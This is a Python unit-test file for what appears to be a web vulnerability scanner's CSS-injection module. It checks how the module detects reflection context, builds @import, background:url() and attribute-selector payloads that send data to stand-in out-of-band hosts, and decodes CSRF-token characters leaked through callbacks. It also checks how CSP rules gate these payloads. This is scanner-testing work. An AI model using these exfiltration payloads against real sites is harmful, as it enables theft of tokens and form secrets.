import unittest
import types

import xf_csp
import xf_css
import xf_evidence
import xf_filterinfer
import xf_points
import xf_verify


class CssContextTests(unittest.TestCase):
    def test_css_block_kind(self):
        html = "<html><head><style>body{color:red}</style></head></html>"
        info = xf_points.css_reflection_kind(html, "red")
        self.assertEqual(info["kind"], "block")
        self.assertFalse(info["ctx"]["in_comment"])

    def test_css_block_comment_kind(self):
        html = "<style>/* canary1 */ body{color:red}</style>"
        info = xf_points.css_reflection_kind(html, "canary1")
        self.assertEqual(info["kind"], "block")
        self.assertTrue(info["ctx"]["in_comment"])

    def test_css_inline_midvalue_kind(self):
        html = '<div style="color:canary2">x</div>'
        info = xf_points.css_reflection_kind(html, "canary2")
        self.assertEqual(info["kind"], "inline")
        self.assertTrue(info["ctx"]["in_value"])
        self.assertEqual(info["ctx"]["quote"], "double")

    def test_style_element_with_attrs_is_block_not_inline(self):
        # The reflection is the raw content of <style nonce="...">; the nonce
        # is an attribute of the element, not a style="" attribute. It must be
        # treated as a block surface so the element nonce authorizes the CSS.
        html = '<html><head><style nonce="n-abc123">body{color:canary2}</style></head></html>'
        info = xf_points.css_reflection_kind(html, "canary2")
        self.assertEqual(info["kind"], "block")
        self.assertTrue(info["ctx"]["in_value"])
        self.assertIn("nonce", info["ctx"]["style_tag_attrs"])

    def test_block_declaration_value_detected(self):
        info = xf_points.css_reflection_kind(
            "<style>body{color:canary2}</style>", "canary2")
        self.assertEqual(info["kind"], "block")
        self.assertTrue(info["ctx"]["in_value"])

    def test_block_rule_level_is_not_declaration_value(self):
        info = xf_points.css_reflection_kind(
            "<style>.a{color:red}.b canary2{}</style>", "canary2")
        self.assertEqual(info["kind"], "block")
        self.assertFalse(info["ctx"]["in_value"])

    def test_css_inline_empty_kind(self):
        info = xf_points.css_reflection_kind('<div style="canary3">x</div>', "canary3")
        self.assertEqual(info["kind"], "inline")
        self.assertFalse(info["ctx"]["in_value"])

    def test_css_attr_is_target_not_sink(self):
        html = '<input type="hidden" name="csrf_token" value="canary4">'
        info = xf_points.css_reflection_kind(html, "canary4")
        self.assertEqual(info["kind"], "attr")
        self.assertEqual(info["element"]["tag"], "input")
        self.assertEqual(info["element"]["attr"], "value")

    def test_css_targets_flags_secrets(self):
        html = ('<input type="hidden" name="csrf_token" value="tok-abc123">'
                '<input type="text" name="q" value="alice">'
                '<div class="noise" data-value=""></div>')
        ts = {t["name"]: t for t in xf_points.css_targets(html)}
        self.assertTrue(ts["csrf_token"]["sensitive"])
        self.assertEqual(ts["csrf_token"]["attr"], "value")
        self.assertNotIn("noise", ts)


class CssBreakoutTests(unittest.TestCase):
    def test_breakout_comment_needs_close(self):
        self.assertIn("*/", xf_css.breakout_for("block", {"in_comment": True})[0])

    def test_breakout_inline_midvalue_starts_declaration(self):
        prefixes = xf_css.breakout_for("inline", {"in_value": True, "quote": "double"})
        self.assertTrue(all(p.rstrip().endswith((";", "}")) for p in prefixes))


class CssPayloadTests(unittest.TestCase):
    def test_surface_detection(self):
        self.assertEqual(xf_css.surface({"context": "css", "tag": "style"}), "css_block")
        self.assertEqual(
            xf_css.surface({"context": "css", "tag": "div", "attr": "style"}),
            "css_inline")
        self.assertEqual(xf_css.surface({"context": "html", "tag": "div"}), "")

    def test_enriched_context_wins_surface_kind(self):
        # css_kind from css_reflection_kind beats the attr heuristic: a
        # <style nonce=...> reflection is block content, not a style="" attr.
        self.assertEqual(
            xf_css.surface({"context": "css", "tag": "style", "attr": "nonce",
                            "css_kind": "block"}), "css_block")

    def test_block_value_position_emits_bare_declaration_only(self):
        # body{color:REF}: only a bare declaration is valid; @import/selector
        # rules nested inside a rule block are dropped by renderers.
        vectors = xf_css.fetch_vectors(
            "block", "http://o:8888", "t", {"in_value": True, "css_kind": "block"})
        names = {v.shape for v in vectors}
        self.assertEqual(names, {"fetch"})
        bg = next(v for v in vectors if v.shape == "fetch")
        self.assertTrue(bg.payload.startswith(";background:url("))
        self.assertNotIn("body{", bg.payload)

    def test_inline_dq_attribute_uses_single_quoted_url(self):
        # style="color:REF" -- url("...") would collide with the attribute
        # delimiter and truncate the declaration.
        vectors = xf_css.fetch_vectors(
            "inline", "http://o:8888", "t", {"quote": "double", "in_value": True})
        bg = next(v for v in vectors if v.shape == "fetch")
        self.assertIn("background:url('http://o:8888/t/x')", bg.payload)

    def test_inline_sq_attribute_uses_double_quoted_url(self):
        vectors = xf_css.fetch_vectors(
            "inline", "http://o:8888", "t", {"quote": "single", "in_value": True})
        bg = next(v for v in vectors if v.shape == "fetch")
        self.assertIn('background:url("http://o:8888/t/x")', bg.payload)

    def test_block_raw_position_keeps_import_and_rule_fetch(self):
        names = {v.shape for v in xf_css.fetch_vectors("block", "http://o:8888", "t", {})}
        self.assertLessEqual({"import", "fetch"}, names)

    def test_fetch_vectors_cover_import_and_fetch(self):
        names = {v.shape for v in xf_css.fetch_vectors("block", "http://o:8888", "t")}
        self.assertLessEqual({"import", "fetch"}, names)
        bg = next(v for v in xf_css.fetch_vectors("block", "http://o:8888", "t")
                  if v.name == "fetch-bg")
        self.assertIn("background:url(", bg.payload)
        self.assertIn("http://o:8888/t/x", bg.payload)

    def test_block_payload_embeds_canary_and_leak(self):
        out = dict(xf_css.payloads("css_block", "http://oob/tok", "tok", 4))
        self.assertIn("http://oob/tok/x", out["css:import"])
        self.assertIn("@import", out["css:import"])
        self.assertIn("background:url(", out["css:fetch-bg"])

    def test_inline_payload_is_style_fragment(self):
        out = dict(xf_css.payloads("css_inline", "http://oob/tok", "tok"))
        self.assertTrue(out["css:fetch-bg"].startswith(";background"))
        self.assertIn("http://oob/tok/x", out["css:fetch-bg"])

    def test_selector_payload_is_balanced_and_names_target(self):
        t = {"tag": "input", "name": "csrf_token", "id": "", "attr": "value",
             "label": "x"}
        v = xf_css.selector_vector(t, "http://127.0.0.1:8888", "tok1",
                                   charset="abc", kind="block")
        self.assertEqual(v.payload.count("{"), 3)
        self.assertEqual(v.payload.count("}"), 3)
        self.assertIn('input[name="csrf_token"]', v.payload)
        self.assertIn("background:url(", v.payload)

    def test_decode_chars_from_collaborator_path(self):
        hits = [{"path": "/ctok/7"}, {"path": "/ctok/a"}, {"path": "/ctok/7"}]
        self.assertEqual(xf_css.decode_chars(hits, "ctok"), "7a")

    def test_leaked_reads_path_chars_only_for_own_token(self):
        t = {"tag": "input", "name": "csrf_token", "id": "", "attr": "value",
             "label": "x"}
        v = xf_css.selector_vector(t, "http://o", "tokA", charset="ta", kind="block")
        hits = [{"path": "/css/tokA/t"}, {"path": "/css/tokB/a"},
                {"path": "/css/tokA/p"}]
        self.assertEqual(xf_css.leaked(v, hits), "t")
        self.assertTrue(xf_css.is_hit(v, hits))
        self.assertFalse(xf_css.is_hit(v, [{"path": "/css/tokB/a"}]))

    def test_evidence_is_callback_observed_not_confirmed(self):
        t = {"tag": "input", "name": "csrf_token", "id": "", "attr": "value",
             "label": "x"}
        v = xf_css.selector_vector(t, "http://o", "tokA", charset="ta", kind="block")
        ev = xf_css.evidence(v, [{"path": "/css/tokA/t", "time": 1.0}])
        self.assertEqual(ev["detection_method"], "css-exfil")
        self.assertEqual(ev["chars"], "t")
        self.assertEqual(ev["type"], "css_exfil")
        self.assertEqual(ev["verification"], "CALLBACK_OBSERVED")


class CssCspTests(unittest.TestCase):
    def _csp(self, text):
        return xf_csp.analyze({"Content-Security-Policy": text}, "")

    def test_no_csp_is_fully_feasible(self):
        f = xf_csp.css_exfil_feasible({}, "http://127.0.0.1:8888")
        self.assertTrue(f["feasible"] and f["shape_import"] and f["shape_fetch"])
        self.assertEqual(f["shapes"], ["import", "fetch", "selector"])
        self.assertEqual(f["grade_cap"], "")

    def test_inline_and_external_allowed(self):
        info = {"present": True, "style_src": ["'unsafe-inline'", "https://cdn.example"],
                "style_hosts": ["https://cdn.example"]}
        f = xf_csp.css_exfil_feasible(info)
        self.assertTrue(f["shape_import"] and f["shape_fetch"])
        self.assertEqual(f["grade_cap"], "")

    def test_external_style_denied_but_img_open(self):
        # 'self' is a keyword, not a host: it does not authorize the OOB origin.
        info = self._csp("style-src 'unsafe-inline' 'self'")
        f = xf_csp.css_exfil_feasible(info, "http://127.0.0.1:8888")
        self.assertTrue(f["feasible"])
        self.assertFalse(f["shape_import"])
        # background url() is an image fetch; no img-src/default-src => open
        self.assertTrue(f["shape_fetch"])
        self.assertEqual(f["grade_cap"], "A")

    def test_css_feasible_nonce_block(self):
        f = xf_csp.css_exfil_feasible(
            self._csp("default-src 'none'; style-src 'nonce-n1'; img-src *"),
            "http://127.0.0.1:8888", nonce="n1")
        self.assertTrue(f["css_block_ok"])
        self.assertFalse(f["import_ok"])       # nonce does not travel to @import
        self.assertTrue(f["fetch_ok"])
        self.assertEqual(f["shapes"], ["fetch", "selector"])
        self.assertEqual(f["grade_cap"], "A")

    def test_css_feasible_nonce_without_element_nonce(self):
        f = xf_csp.css_exfil_feasible(
            self._csp("default-src 'none'; style-src 'nonce-n1'; img-src *"),
            "http://127.0.0.1:8888", nonce="")
        self.assertFalse(f["css_block_ok"])
        self.assertFalse(f["css_attr_ok"])
        self.assertEqual(f["shapes"], [])
        self.assertEqual(f["grade_cap"], "R")

    def test_css_feasible_img_none(self):
        f = xf_csp.css_exfil_feasible(
            self._csp("default-src 'none'; style-src * 'unsafe-inline'; img-src 'none'"),
            "http://127.0.0.1:8888")
        self.assertTrue(f["import_ok"])
        self.assertFalse(f["fetch_ok"])
        self.assertEqual(f["shapes"], ["import"])
        self.assertEqual(f["grade_cap"], "A")

    def test_css_feasible_style_none(self):
        f = xf_csp.css_exfil_feasible(self._csp("style-src 'none'; img-src *"),
                                      "http://127.0.0.1:8888")
        self.assertEqual(f["shapes"], [])
        self.assertEqual(f["grade_cap"], "R")

    def test_css_feasible_wildcard_host_match(self):
        info = self._csp("img-src *.oast.fun")
        self.assertTrue(xf_csp.css_exfil_feasible(
            info, "https://a1.oast.fun")["fetch_ok"])
        self.assertFalse(xf_csp.css_exfil_feasible(
            info, "https://a1.example")["fetch_ok"])

    def test_nonce_from_tag_attrs(self):
        self.assertEqual(
            xf_csp.nonce_from_tag_attrs('<style nonce="n1" type="text/css">'), "n1")
        self.assertEqual(xf_csp.nonce_from_tag_attrs("<style>"), "")

    def test_lab_fixture_matrix(self):
        # The 2x2 matrix: style-sink gate (style-src / nonce) x fetch gate
        # (img-src). Each row mirrors a lab fixture in lab.py.
        oob = "http://127.0.0.1:8888"
        matrix = [
            ("no CSP", None, "", ["import", "fetch", "selector"], ""),
            ("css_csp_img",
             # style-src 'unsafe-inline' opens the inline gate but names no
             # host, so @import cannot fetch an external sheet; img-src 'none'
             # kills background:url()/selector. Both gates end up shut.
             "default-src 'none'; style-src 'unsafe-inline'; img-src 'none'",
             "", [], "R"),
            ("css_csp_import",
             "default-src 'none'; style-src * 'unsafe-inline'; img-src 'none'",
             "", ["import"], "A"),
            ("css_nonce_block",
             "default-src 'none'; style-src 'nonce-n-abc123'; img-src *",
             "n-abc123", ["fetch", "selector"], "A"),
            ("css_nonce_attr(no element nonce)",
             "default-src 'none'; style-src 'nonce-n-abc123'; img-src *",
             "", [], "R"),
            ("css_csp_none",
             "default-src 'none'; style-src 'none'; img-src *",
             "", [], "R"),
        ]
        for name, policy, nonce, shapes, cap in matrix:
            info = self._csp(policy) if policy else {}
            f = xf_csp.css_exfil_feasible(info, oob, nonce=nonce)
            self.assertEqual(f["shapes"], shapes, name)
            self.assertEqual(f["grade_cap"], cap, name)

    def test_inline_forbidden_is_reflection_capped(self):
        f = xf_csp.css_exfil_feasible(
            self._csp("style-src 'none'; img-src *"),
            "http://127.0.0.1:8888")
        self.assertFalse(f["feasible"])
        self.assertEqual(f["grade_cap"], "R")

    def test_csp_img_none_blocks_fetch_and_selector(self):
        info = xf_csp.analyze({"Content-Security-Policy":
                               "default-src 'none'; style-src 'unsafe-inline'; "
                               "img-src 'none'"}, "")
        f = xf_csp.css_exfil_feasible(info)
        self.assertFalse(f["shape_fetch"])
        self.assertFalse(f["shape_b"])

    def test_csp_import_only_allows_import_not_fetch(self):
        info = xf_csp.analyze({"Content-Security-Policy":
                               "default-src 'none'; style-src * 'unsafe-inline'; "
                               "img-src 'none'"}, "")
        f = xf_csp.css_exfil_feasible(info)
        self.assertTrue(f["shape_import"])
        self.assertFalse(f["shape_fetch"])
        self.assertFalse(f["shape_b"])
        self.assertTrue(f["feasible"])

    def test_analyze_exposes_style_and_img_src(self):
        info = xf_csp.analyze(
            {"Content-Security-Policy":
             "default-src 'self'; style-src 'unsafe-inline' https://oob.test; "
             "img-src https://oob.test"}, "")
        self.assertIn("https://oob.test", info["style_hosts"])
        self.assertTrue(info["style_unsafe_inline"])
        self.assertEqual(info["img_src"], ["https://oob.test"])


class CssGradingTests(unittest.TestCase):
    def test_callback_is_a_tier_and_never_v(self):
        cand = {"name": "css:css_block", "context": "css", "status": "BLIND",
                "css_exfil": True}
        tier, method, reason = xf_evidence.grade({}, cand)
        self.assertEqual(tier, "A")
        self.assertEqual(method, "css-exfil")
        self.assertNotEqual(tier, "V")

    def test_unobserved_is_reflection_not_confirmed(self):
        cand = {"name": "css:css_inline", "context": "css",
                "status": "CANDIDATE", "css_exfil": True}
        tier, method, _ = xf_evidence.grade({}, cand)
        self.assertEqual((tier, method), ("R", "css-exfil"))

    def test_csp_blocked_css_is_informational(self):
        cand = {"name": "css:css_block", "context": "css",
                "status": "CANDIDATE", "css_exfil": True, "grade_cap": "I"}
        tier, method, reason = xf_evidence.grade({}, cand)
        self.assertEqual(tier, "I")
        self.assertIn("CSP", reason)

    def test_csp_blocked_css_grade_cap_r_is_reflection(self):
        cand = {"name": "css:css_block", "context": "css",
                "status": "CANDIDATE", "css_exfil": True, "grade_cap": "R"}
        tier, method, _ = xf_evidence.grade({}, cand)
        self.assertEqual((tier, method), ("R", "css-exfil"))

    def test_verify_annotate_keeps_css_reason(self):
        cand = {"name": "css:css_block", "status": "BLIND", "css_exfil": True,
                "verification_reason": "CSS exfil callback observed"}
        results = [{"location": "query", "param": "q", "candidates": [cand]}]
        xf_verify.annotate(results)
        self.assertEqual(cand["verification"], xf_verify.FINDING_CALLBACK)
        self.assertIn("CSS exfil", cand["verification_reason"])
        self.assertNotEqual(cand["verification"], xf_verify.FINDING_CONFIRMED)

    def test_verify_annotate_candidate_without_provider(self):
        cand = {"name": "css:css_inline", "status": "CANDIDATE",
                "css_exfil": True,
                "verification_reason": "no OOB provider configured"}
        xf_verify.annotate([{"candidates": [cand]}])
        self.assertEqual(cand["verification"], xf_verify.FINDING_CANDIDATE)
        self.assertEqual(cand["verification_reason"], "no OOB provider configured")


class CssDeliveryTests(unittest.TestCase):
    def _opts(self, target=""):
        return types.SimpleNamespace(css_exfil_chars=4, css_selector_target=target)

    def test_no_provider_still_fires_and_is_honest(self):
        sent = []

        def send_fn(factory, limiter, point, value, opts, **kw):
            sent.append(value)
            return object()

        result = {}
        info = xf_css.deliver(
            object(), self._opts(), {}, result,
            {"context": "css", "tag": "style"},
            csp_info={}, send_fn=send_fn, limiter=None, factory=None)
        self.assertGreaterEqual(info["vectors_sent"], 1)
        self.assertTrue(sent)
        cand = result["candidates"][0]
        self.assertNotEqual(cand["status"], "CONFIRMED")
        self.assertIn("no OOB provider", cand["verification_reason"])

    def test_deliver_respects_csp_shapes(self):
        sent = []

        def send_fn(factory, limiter, point, value, opts, **kw):
            sent.append(value)
            return object()

        csp = xf_csp.analyze({"Content-Security-Policy":
                              "default-src 'none'; style-src * 'unsafe-inline'; "
                              "img-src 'none'"}, "")
        result = {}
        xf_css.deliver(object(), self._opts(), {}, result,
                       {"context": "css", "tag": "style"}, csp_info=csp,
                       send_fn=send_fn, limiter=None, factory=None)
        self.assertTrue(any("@import" in s for s in sent))
        self.assertFalse(any("background:url(" in s for s in sent))

    def test_selector_target_produces_selector_vector(self):
        sent = []

        def send_fn(factory, limiter, point, value, opts, **kw):
            sent.append(value)
            return object()

        result = {}
        xf_css.deliver(object(), self._opts("csrf_token"), {},
                       result, {"context": "css", "tag": "style"},
                       csp_info={}, send_fn=send_fn, limiter=None, factory=None)
        self.assertTrue(any('name="csrf_token"' in s for s in sent))

    def test_deliver_sends_nothing_when_all_shapes_blocked(self):
        sent = []

        def send_fn(factory, limiter, point, value, opts, **kw):
            sent.append(value)
            return object()

        csp = xf_csp.analyze({"Content-Security-Policy":
                              "style-src 'none'; img-src *"}, "")
        result = {}
        info = xf_css.deliver(object(), self._opts(), {}, result,
                              {"context": "css", "tag": "style"}, csp_info=csp,
                              send_fn=send_fn, limiter=None, factory=None)
        self.assertEqual(info["vectors_sent"], 0)
        self.assertFalse(sent)
        self.assertEqual(result["candidates"][0]["grade_cap"], "R")
        self.assertIn("blocked by CSP", result["candidates"][0]["csp_verdict"])

    def test_callback_absorb_upgrades_to_callback(self):
        result = {"candidates": [{"name": "css:css_block", "status": "CANDIDATE",
                                  "css_exfil": True}],
                  "css_exfil": {"token": "ctok", "provider": "collaborator"}}
        ok = xf_css.absorb(result, [{"path": "/ctok/q"}])
        self.assertTrue(ok)
        self.assertEqual(result["candidates"][0]["status"], "BLIND")
        self.assertEqual(result["css_exfil"]["chars_leaked"], "q")

    def test_meta_aggregates(self):
        results = [
            {"css_exfil": {"provider": "collaborator", "vectors_sent": 2,
                           "hits": [1], "chars_leaked": "a"}},
            {"css_exfil": {"provider": "collaborator", "vectors_sent": 1,
                           "hits": [], "chars_leaked": ""}},
        ]
        m = xf_css.meta(results)
        self.assertEqual(m["vectors_sent"], 3)
        self.assertEqual(m["hits"], 1)
        self.assertEqual(m["chars_leaked"], "a")


class FilterInferCssTokens(unittest.TestCase):
    def test_css_tokens_present(self):
        names = {n for n, _ in xf_filterinfer.TOKENS}
        self.assertIn("style-url", names)
        self.assertIn("at-import", names)
        values = dict(xf_filterinfer.TOKENS)
        self.assertEqual(values["style-url"], "url(")
        self.assertEqual(values["at-import"], "@import")


if __name__ == "__main__":
    unittest.main()
